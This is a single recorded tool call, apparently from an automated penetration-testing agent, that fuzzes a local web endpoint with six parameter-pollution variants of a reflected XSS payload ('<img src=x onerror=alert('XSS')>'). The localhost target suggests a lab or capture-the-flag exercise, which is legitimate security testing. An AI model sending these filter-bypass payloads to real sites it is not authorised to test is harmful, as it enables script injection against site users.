# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"Failed","max-requests":6,"packet":"GET /page?{{params(qs)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","variables":{"qs":["name=safe%26name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E","Name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E","name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E%00","name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E%23","name[]=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E","name=%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E"]}},"identifier":"param_pollution"}
```

